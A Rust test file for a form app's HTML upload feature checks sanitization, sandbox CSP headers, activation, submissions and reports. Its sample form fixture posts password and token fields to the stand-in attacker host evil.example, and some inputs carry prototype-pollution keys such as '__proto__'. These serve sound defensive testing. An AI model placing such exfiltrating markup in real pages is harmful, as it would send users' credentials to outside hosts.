mod support;

use app::seeders::{DEMO_ADMIN_ID, DEMO_API_TOKEN, DEMO_PROJECT_PRODI_ID, DEMO_WORKSPACE_ID};
use laravel::testing::prelude::*;
use serde_json::{Value, json};
use support::{create_api_token, create_member, create_role, demo_id, principal, seed_demo};

fn ts(raw: &str) -> laravel::time::Timestamp {
    raw.parse::<laravel::time::Timestamp>().expect("timestamp")
}

fn inertia_page_json(response: &laravel::testing::TestResponse) -> Value {
    let text = response.text();
    let (_, rest) = text
        .split_once(r#"type="application/json">"#)
        .expect("inertia page JSON script");
    let (payload, _) = rest.split_once("</script>").expect("inertia script end");
    serde_json::from_str(payload).expect("valid inertia page payload")
}

const SAMPLE_HTML: &str = r#"<!DOCTYPE html>
<html>
<head><title>Formulir HTML</title></head>
<body>
<form action="https://evil.example/submit" method="post">
  <input name="full_name" required>
  <input name="email" type="email">
  <input name="age" type="number">
  <select name="choice"><option value="a">A</option><option value="b">B</option></select>
  <input type="checkbox" name="interests" value="tech">
  <input type="checkbox" name="interests" value="art">
  <input type="radio" name="gender" value="f">
  <input type="radio" name="gender" value="m">
  <input type="password" name="secret">
  <input type="hidden" name="api_token" value="x">
  <textarea name="notes"></textarea>
</form>
<object data="https://evil.example/object">object-body</object>
<script>window.__htmlFormReady = true;</script>
</body>
</html>"#;

async fn create_html_page(app: &Application) -> (String, String) {
    let created = app
        .post("/api/v1/pages")
        .token(DEMO_API_TOKEN)
        .json(json!({
            "project_id": DEMO_PROJECT_PRODI_ID,
            "title": "Formulir HTML QA",
            "slug": "formulir-html-qa",
            "initial_draft": {
                "settings": {
                    "collect_responses": false,
                    "shared_report": { "enabled": true, "visible_fields": ["f_email"] }
                }
            }
        }))
        .await;
    created.assert_created();
    let page_id = created.json()["asset"]["id"].as_str().expect("page id").to_owned();
    let slug = created.json()["asset"]["slug"].as_str().expect("slug").to_owned();
    (page_id, slug)
}

async fn upload_sample(app: &Application, page_id: &str, expected_revision: i64) -> laravel::testing::TestResponse {
    app.post(format!("/api/v1/pages/{page_id}/html"))
        .token(DEMO_API_TOKEN)
        .json(json!({
            "expected_revision": expected_revision,
            "file_name": "form.html",
            "html": SAMPLE_HTML
        }))
        .await
}

#[laravel::test]
async fn api_html_upload_activation_bridge_submission_and_shared_report(app: Application) -> laravel::Result<()> {
    seed_demo(&app).await;
    app.travel_to(ts("2026-06-09T09:00:00Z"));
    let workspace_id = demo_id(DEMO_WORKSPACE_ID);
    let project_id = demo_id(DEMO_PROJECT_PRODI_ID);
    let (page_id, slug) = create_html_page(&app).await;
    let html_url = format!("/api/v1/pages/{page_id}/html");
    let activate_url = format!("/api/v1/pages/{page_id}/html/activate");

    app.post(&html_url)
        .json(json!({ "expected_revision": 1, "file_name": "form.html", "html": SAMPLE_HTML }))
        .await
        .assert_unauthorized();

    // Member without page edit permission cannot upload or activate HTML.
    create_role(workspace_id, "html_responses", "HTML Responses", &["responses"]).await?;
    let responses_only = create_member(
        workspace_id,
        "html.responses@example.test",
        "HTML Responses",
        "html_responses",
        &[project_id],
    )
    .await?;
    create_api_token(responses_only.user.id, workspace_id, "html-responses-token").await?;
    app.post(&html_url)
        .token("html-responses-token")
        .json(json!({ "expected_revision": 1, "file_name": "form.html", "html": SAMPLE_HTML }))
        .await
        .assert_forbidden();

    // File and HTML validation gates.
    app.post(&html_url)
        .token(DEMO_API_TOKEN)
        .json(json!({ "expected_revision": 1, "file_name": "notes.txt", "html": "<form></form>" }))
        .await
        .assert_unprocessable()
        .assert_json_path("code", "VALIDATION_FAILED")
        .assert_json_path("field_errors.file_name", "file_name must use a .htm or .html extension");
    app.post(&html_url)
        .token(DEMO_API_TOKEN)
        .json(json!({ "expected_revision": 1, "file_name": "FORM.HTML", "html": "   \n\t " }))
        .await
        .assert_status(400)
        .assert_json_path("code", "VALIDATION_FAILED");
    app.post(&html_url)
        .token(DEMO_API_TOKEN)
        .json(json!({ "expected_revision": 1, "file_name": "form.htm", "html": "<input name=\"Constructor\">" }))
        .await
        .assert_status(400)
        .assert_json_path("code", "PROTOTYPE_POLLUTION");
    let oversized = "a".repeat(500_001);
    app.post(&html_url)
        .token(DEMO_API_TOKEN)
        .json(json!({ "expected_revision": 1, "file_name": "big.html", "html": oversized }))
        .await
        .assert_status(400)
        .assert_json_path("code", "HTML_TOO_LARGE");
    upload_sample(&app, &page_id, 99)
        .await
        .assert_status(409)
        .assert_json_path("code", "REVISION_CONFLICT");

    // Upload saves sanitized source, fields, and html_collect=false; collect_responses stays untouched until activation.
    let uploaded = upload_sample(&app, &page_id, 1).await;
    uploaded
        .assert_ok()
        .assert_json_path("asset.revision", 2)
        .assert_json_path("draft.revision", 2)
        .assert_json_path("draft.settings.html_file_name", "form.html")
        .assert_json_path("draft.settings.html_collect", false)
        .assert_json_path("draft.settings.collect_responses", false)
        .assert_json_path("draft.settings.html_fields.0.id", "html-0")
        .assert_json_path("draft.settings.html_fields.0.name", "full_name")
        .assert_json_path("draft.settings.html_fields.0.type", "text")
        .assert_json_path("draft.settings.html_fields.0.required", true)
        .assert_json_path("draft.settings.html_fields.6.name", "secret")
        .assert_json_path("draft.settings.html_fields.6.sensitive", true)
        .assert_json_path("draft.settings.html_fields.7.name", "api_token")
        .assert_json_path("draft.settings.html_fields.7.sensitive", true)
        .assert_json_path("draft.settings.html_fields.8.name", "notes")
        .assert_json_path("draft.settings.html_fields.8.type", "textarea")
        .assert_json_path("draft.settings.shared_report.visible_fields", json!(["f_email"]));
    let source = uploaded.json()["draft"]["settings"]["html_source"]
        .as_str()
        .expect("html source")
        .to_owned();
    assert!(source.contains(r#"action="about:blank""#), "source={source}");
    assert!(!source.contains("<object"), "source={source}");
    assert!(!source.contains("object-body"), "source={source}");
    assert!(!source.contains("https://evil.example"), "source={source}");
    assert!(source.contains("window.__htmlFormReady = true"), "source={source}");
    assert!(source.contains("Content-Security-Policy"), "source={source}");
    assert_eq!(
        uploaded.json()["draft"]["settings"]["html_fields"]
            .as_array()
            .map(Vec::len),
        Some(9)
    );

    // Preview published HTML exposes the sandbox HTML but refuses submissions.
    app.post(format!("/api/v1/pages/{page_id}/publish"))
        .token(DEMO_API_TOKEN)
        .await
        .assert_ok();
    let preview_public = app.get(format!("/api/v1/public/pages/{slug}")).await;
    preview_public
        .assert_ok()
        .assert_json_path("html.collect", false)
        .assert_json_path("html.file_name", "form.html")
        .assert_json_path("html.fields.0.id", "html-0");
    app.post(format!("/api/v1/public/pages/{slug}/submit"))
        .json(json!({
            "expected_version": 1,
            "answers": { "html-0": "Budi", "html-1": "budi@example.test", "html-2": "30", "html-3": "a" }
        }))
        .await
        .assert_forbidden()
        .assert_json_path("code", "FORM_CLOSED");

    // Activation requires current revision and forces collect_responses plus union of report visible fields.
    app.post(&activate_url)
        .token(DEMO_API_TOKEN)
        .json(json!({ "expected_revision": 1, "active": true }))
        .await
        .assert_status(409)
        .assert_json_path("code", "REVISION_CONFLICT");
    let activated = app
        .post(&activate_url)
        .token(DEMO_API_TOKEN)
        .json(json!({ "expected_revision": 2, "active": true }))
        .await;
    activated
        .assert_ok()
        .assert_json_path("asset.revision", 3)
        .assert_json_path("draft.revision", 3)
        .assert_json_path("draft.settings.html_collect", true)
        .assert_json_path("draft.settings.collect_responses", true)
        .assert_json_path(
            "draft.settings.shared_report.visible_fields",
            json!([
                "f_email", "html-0", "html-1", "html-2", "html-3", "html-4", "html-5", "html-8"
            ]),
        );
    app.post(format!("/api/v1/pages/{page_id}/publish"))
        .token(DEMO_API_TOKEN)
        .await
        .assert_ok();

    let public_page = app.get(format!("/api/v1/public/pages/{slug}")).await;
    public_page
        .assert_ok()
        .assert_json_path("version", 2)
        .assert_json_path("html.collect", true)
        .assert_json_path("settings.collect_responses", true)
        .assert_json_path("html.fields.8.name", "notes");

    // Public HTML document carries the bridge script and an isolated CSP (not the app nonce CSP).
    let html_document = app
        .get(format!("/api/v1/public/pages/{slug}/html?bridge_token=qa_bridge_token"))
        .await;
    html_document
        .assert_ok()
        .assert_header("content-type", "text/html; charset=utf-8")
        .assert_header("cache-control", "private, no-store")
        .assert_header(
            "permissions-policy",
            "geolocation=(), microphone=(), camera=(), payment=()",
        );
    let csp = html_document
        .header("content-security-policy")
        .expect("sandbox HTML CSP header");
    assert!(csp.contains("sandbox allow-scripts allow-forms"), "csp={csp}");
    assert!(csp.contains("script-src 'unsafe-inline'"), "csp={csp}");
    assert!(csp.contains("frame-ancestors 'self'"), "csp={csp}");
    assert!(!csp.contains("strict-dynamic"), "csp={csp}");
    let document = html_document.text();
    assert!(document.contains("data-tautan-bridge=\"1\""), "document={document}");
    assert!(document.contains("qa_bridge_token"), "document={document}");
    assert!(document.contains("\"html-0\""), "document={document}");
    assert!(document.contains(r#"action="about:blank""#), "document={document}");
    assert!(!document.contains("<object"), "document={document}");

    // Server-side HTML answer validation: required, type limits, then successful submission.
    app.post(format!("/api/v1/public/pages/{slug}/submit"))
        .json(json!({ "expected_version": 2, "answers": { "html-1": "budi@example.test" } }))
        .await
        .assert_unprocessable()
        .assert_json_path("code", "VALIDATION_FAILED")
        .assert_json_path("field_errors.html-0", "full_name is required");
    app.post(format!("/api/v1/public/pages/{slug}/submit"))
        .json(json!({ "expected_version": 2, "answers": { "html-0": 42 } }))
        .await
        .assert_unprocessable()
        .assert_json_path("field_errors.html-0", "invalid answer");
    app.post(format!("/api/v1/public/pages/{slug}/submit"))
        .json(json!({
            "expected_version": 2,
            "answers": {
                "html-0": "Budi",
                "html-1": "budi@example.test",
                "html-2": "30",
                "html-3": "a",
                "html-4": ["tech", "art"],
                "html-5": "m",
                "html-6": "rahasia123",
                "html-7": "token-value",
                "html-8": "Catatan peserta",
                "unknown-answer": "diabaikan"
            }
        }))
        .await
        .assert_created()
        .assert_json_path("success", true);
    let submitted = app
        .post(format!("/api/v1/public/pages/{slug}/submit"))
        .json(json!({
            "expected_version": 2,
            "answers": {
                "html-0": "Siti",
                "html-1": "siti@example.test",
                "html-2": "22",
                "html-3": "b",
                "html-4": ["art"],
                "html-5": "f",
                "html-6": "rahasia456",
                "html-7": "token-value-2",
                "html-8": "Catatan kedua"
            }
        }))
        .await;
    submitted.assert_created();
    let submission_id = submitted.json()["receipt"]["submission_id"]
        .as_str()
        .expect("submission id")
        .to_owned();
    let detail = app
        .get(format!("/api/v1/assets/{page_id}/submissions/{submission_id}"))
        .token(DEMO_API_TOKEN)
        .await;
    detail
        .assert_ok()
        .assert_json_path("answers.html-0.field_id", "html-0")
        .assert_json_path("answers.html-0.label", "full_name")
        .assert_json_path("answers.html-0.value", "Siti")
        .assert_json_path("answers.html-4.value", json!(["art"]))
        .assert_json_path("answers.html-5.value", "f")
        .assert_json_path("answers.html-6.type", "password")
        .assert_json_path("answers.html-6.sensitive", true);
    assert!(detail.json()["answers"].get("unknown-answer").is_none());
    let list = app
        .get(format!("/api/v1/assets/{page_id}/submissions"))
        .token(DEMO_API_TOKEN)
        .await;
    list.assert_ok().assert_json_path("total", 2);

    // Shared report sees the HTML fields and unioned visible fields.
    let meta = app.get(format!("/api/v1/public/reports/{slug}/meta")).await;
    meta.assert_ok().assert_json_path(
        "settings.visible_fields",
        json!([
            "f_email", "html-0", "html-1", "html-2", "html-3", "html-4", "html-5", "html-8"
        ]),
    );
    let report = app.get(format!("/api/v1/public/reports/{slug}")).await;
    report.assert_ok();
    let metrics = report.json()["report"]["metrics"].as_object().expect("metrics").clone();
    assert!(metrics.contains_key("html-0"), "metrics={metrics:?}");
    assert!(metrics.contains_key("html-1"), "metrics={metrics:?}");
    assert!(!metrics.contains_key("html-6"), "metrics={metrics:?}");
    assert!(!metrics.contains_key("html-7"), "metrics={metrics:?}");
    assert_eq!(metrics["html-0"]["total_answers"], 2);
    assert_eq!(metrics["html-4"]["total_answers"], 2);

    // Deactivation returns to preview without deleting source.
    app.post(&activate_url)
        .token(DEMO_API_TOKEN)
        .json(json!({ "expected_revision": 3, "active": false }))
        .await
        .assert_ok()
        .assert_json_path("draft.revision", 4)
        .assert_json_path("draft.settings.html_collect", false)
        .assert_json_path("draft.settings.html_source", source.as_str());

    // Delete requires current revision and prunes HTML report fields; normal forms work again.
    app.delete(format!("/api/v1/pages/{page_id}/html"))
        .token(DEMO_API_TOKEN)
        .await
        .assert_status(409)
        .assert_json_path("code", "REVISION_CONFLICT");
    let removed = app
        .delete(format!("/api/v1/pages/{page_id}/html?expected_revision=4"))
        .token(DEMO_API_TOKEN)
        .await;
    removed
        .assert_ok()
        .assert_json_path("asset.revision", 5)
        .assert_json_path("draft.settings.html_collect", false)
        .assert_json_path("draft.settings.shared_report.visible_fields", json!(["f_email"]));
    let removed_settings = &removed.json()["draft"]["settings"];
    assert!(removed_settings.get("html_source").is_none());
    assert!(removed_settings.get("html_fields").is_none());
    app.post(format!("/api/v1/pages/{page_id}/publish"))
        .token(DEMO_API_TOKEN)
        .await
        .assert_ok();
    app.post(format!("/api/v1/public/pages/{slug}/submit"))
        .json(json!({ "answers": { "f_name": "Nama Normal", "f_email": "normal@example.test" } }))
        .await
        .assert_created();
    Ok(())
}

#[laravel::test]
async fn api_html_page_survives_locked_publication_and_requires_unlock_token(app: Application) -> laravel::Result<()> {
    seed_demo(&app).await;
    app.travel_to(ts("2026-06-09T10:00:00Z"));
    let (page_id, slug) = create_html_page(&app).await;
    upload_sample(&app, &page_id, 1).await.assert_ok();
    app.post(format!("/api/v1/pages/{page_id}/html/activate"))
        .token(DEMO_API_TOKEN)
        .json(json!({ "expected_revision": 2, "active": true }))
        .await
        .assert_ok();
    // Updating another setting keeps HTML source/fields/collect intact.
    app.put(format!("/api/v1/pages/{page_id}/draft"))
        .token(DEMO_API_TOKEN)
        .json(json!({
            "expected_revision": 3,
            "settings": { "protected": true, "password": "rahasia-html" }
        }))
        .await
        .assert_ok()
        .assert_json_path("draft.revision", 4)
        .assert_json_path("draft.settings.html_collect", true)
        .assert_json_path("draft.settings.html_file_name", "form.html")
        .assert_json_path("draft.settings.html_fields.0.id", "html-0")
        .assert_json_path("draft.settings.collect_responses", true);
    app.post(format!("/api/v1/pages/{page_id}/publish"))
        .token(DEMO_API_TOKEN)
        .await
        .assert_ok();

    let locked_page = app.get(format!("/api/v1/public/pages/{slug}")).await;
    locked_page.assert_ok().assert_json_path("locked", true);
    let locked_json = locked_page.json();
    assert!(locked_json.get("fields").is_none(), "locked={locked_json}");
    assert!(locked_json.get("html").is_none(), "locked={locked_json}");
    assert!(
        !locked_page.text().contains("window.__htmlFormReady"),
        "locked response must not leak HTML source"
    );
    app.get(format!("/api/v1/public/pages/{slug}/html?bridge_token=locked"))
        .await
        .assert_forbidden()
        .assert_json_path("code", "PAGE_LOCKED");

    let unlocked = app
        .post(format!("/api/v1/public/pages/{slug}/unlock"))
        .json(json!({ "password": "rahasia-html" }))
        .await;
    unlocked
        .assert_ok()
        .assert_json_path("page.locked", false)
        .assert_json_path("page.html.collect", true)
        .assert_json_path("page.html.file_name", "form.html")
        .assert_json_path("page.html.fields.0.id", "html-0");
    let unlock_token = unlocked.json()["unlock_token"]
        .as_str()
        .expect("unlock token")
        .to_owned();
    assert!(!unlock_token.is_empty());
    app.get(format!(
        "/api/v1/public/pages/{slug}/html?bridge_token=unlocked&unlock_token={unlock_token}"
    ))
    .await
    .assert_ok();
    app.post(format!("/api/v1/public/pages/{slug}/submit"))
        .json(json!({
            "answers": {
                "html-0": "Budi", "html-1": "budi@example.test", "html-2": "30", "html-3": "a"
            }
        }))
        .await
        .assert_forbidden()
        .assert_json_path("code", "PAGE_LOCKED");
    app.post(format!("/api/v1/public/pages/{slug}/submit"))
        .json(json!({
            "unlock_token": unlock_token.as_str(),
            "answers": {
                "html-0": "Budi", "html-1": "budi@example.test", "html-2": "30", "html-3": "a"
            }
        }))
        .await
        .assert_created();
    Ok(())
}

#[laravel::test]
async fn web_page_editor_validates_html_previews_activates_and_deletes(app: Application) -> laravel::Result<()> {
    seed_demo(&app).await;
    app.travel_to(ts("2026-06-09T11:00:00Z"));
    let admin = principal(DEMO_ADMIN_ID, DEMO_WORKSPACE_ID).await;
    let created = app
        .post("/api/v1/pages")
        .token(DEMO_API_TOKEN)
        .json(json!({
            "project_id": DEMO_PROJECT_PRODI_ID,
            "title": "Web HTML QA",
            "slug": "web-html-qa"
        }))
        .await;
    created.assert_created();
    let page_id = created.json()["asset"]["id"].as_str().expect("page id").to_owned();
    let page_url = format!("/pages/{page_id}");

    let initial = app.get(&page_url).acting_as(&admin).await;
    initial
        .assert_ok()
        .assert_inertia()
        .component("Pages/Index")
        .equals("selected.draft.settings.html_collect", false);
    let initial_json = inertia_page_json(&initial);
    assert!(
        initial_json["props"]["selected"]["draft"]["settings"]
            .get("html_source")
            .is_none()
    );

    // Web validation endpoint used by the uploader (session + XSRF protected).
    let validate = app
        .post("/pages/html/validate")
        .acting_as(&admin)
        .header("accept", "application/json")
        .json(json!({ "html": SAMPLE_HTML }))
        .await;
    validate
        .assert_ok()
        .assert_header("cache-control", "private, no-store")
        .assert_json_path("fields.0.id", "html-0")
        .assert_json_path("fields.0.name", "full_name")
        .assert_json_path("form_count", 1)
        .assert_json_path("has_inputs", true);
    let invalid = app
        .post("/pages/html/validate")
        .acting_as(&admin)
        .header("accept", "application/json")
        .json(json!({ "html": "<input name=\"__proto__\">" }))
        .await;
    assert!(invalid.status().is_client_error());

    let uploaded = app
        .post(format!("/pages/{page_id}/html"))
        .acting_as(&admin)
        .json(json!({ "expected_revision": 1, "file_name": "form.html", "html": SAMPLE_HTML }))
        .await;
    uploaded.assert_redirect_to(&page_url);
    let after_upload = app.get(&page_url).acting_as(&admin).with_cookies_from(&uploaded).await;
    after_upload
        .assert_ok()
        .assert_inertia()
        .component("Pages/Index")
        .flash("toast", "HTML disimpan sebagai pratinjau.")
        .equals("selected.draft.revision", 2)
        .equals("selected.draft.settings.html_collect", false)
        .equals("selected.draft.settings.html_file_name", "form.html")
        .equals("selected.draft.settings.html_fields.0.id", "html-0");
    let after_upload_json = inertia_page_json(&after_upload);
    assert_eq!(
        after_upload_json["props"]["selected"]["draft"]["settings"]["html_fields"]
            .as_array()
            .map(Vec::len),
        Some(9)
    );

    // Preview document is sandboxed, no-store, and carries the bridge token/script.
    let preview = app
        .get(format!("/pages/{page_id}/html/preview?bridge_token=preview_token_1"))
        .acting_as(&admin)
        .await;
    preview
        .assert_ok()
        .assert_header("content-type", "text/html; charset=utf-8")
        .assert_header("cache-control", "private, no-store")
        .assert_header("x-frame-options", "SAMEORIGIN");
    let preview_csp = preview.header("content-security-policy").expect("preview CSP header");
    assert!(
        preview_csp.contains("sandbox allow-scripts allow-forms"),
        "csp={preview_csp}"
    );
    assert!(!preview_csp.contains("strict-dynamic"), "csp={preview_csp}");
    let preview_body = preview.text();
    assert!(preview_body.contains("data-tautan-bridge=\"1\""));
    assert!(preview_body.contains("preview_token_1"));
    assert!(preview_body.contains("window.__htmlFormReady = true"));
    app.get(format!("/pages/{page_id}/html/preview"))
        .await
        .assert_redirect_to("/login");

    let activated = app
        .post(format!("/pages/{page_id}/html/activate"))
        .acting_as(&admin)
        .json(json!({ "expected_revision": 2, "active": true }))
        .await;
    activated.assert_redirect_to(&page_url);
    let after_activate = app.get(&page_url).acting_as(&admin).with_cookies_from(&activated).await;
    after_activate
        .assert_ok()
        .assert_inertia()
        .component("Pages/Index")
        .flash("toast", "Pengumpulan HTML diaktifkan.")
        .equals("selected.draft.revision", 3)
        .equals("selected.draft.settings.html_collect", true)
        .equals("selected.draft.settings.collect_responses", true);

    let deleted = app
        .delete(format!("/pages/{page_id}/html?expected_revision=3"))
        .acting_as(&admin)
        .await;
    deleted.assert_redirect_to(&page_url);
    let after_delete = app.get(&page_url).acting_as(&admin).with_cookies_from(&deleted).await;
    after_delete
        .assert_ok()
        .assert_inertia()
        .component("Pages/Index")
        .flash("toast", "HTML dihapus.")
        .equals("selected.draft.revision", 4)
        .equals("selected.draft.settings.html_collect", false);
    let after_delete_json = inertia_page_json(&after_delete);
    let settings = &after_delete_json["props"]["selected"]["draft"]["settings"];
    assert!(settings.get("html_source").is_none());
    assert!(settings.get("html_fields").is_none());
    Ok(())
}
